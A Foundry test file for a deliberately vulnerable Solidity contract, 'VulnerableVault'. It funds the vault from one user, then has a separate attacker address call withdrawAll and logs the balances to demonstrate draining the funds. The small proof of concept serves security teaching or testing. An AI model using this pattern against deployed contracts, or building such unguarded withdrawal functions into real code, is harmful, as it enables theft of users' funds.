// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import {VulnerableVault} from "../src/vulnerable/VulnerableVault.sol";

contract VulnerableVaultTest is Test {
    VulnerableVault vault;

    function setUp() public {
        vault = new VulnerableVault();

        address user1 = address(0x1);
        vm.deal(user1, 5 ether);

        vm.prank(user1);
        vault.deposit{value: 5 ether}();
    }

    function testAttack() public {
        address attacker = address(0x99);

        console.log("Vault balance before:", address(vault).balance);
        console.log("Attacker balance before:", attacker.balance);

        vm.prank(attacker);
        vault.withdrawAll();

        console.log("Vault balance after:", address(vault).balance);
        console.log("Attacker balance after:", attacker.balance);
    }
}
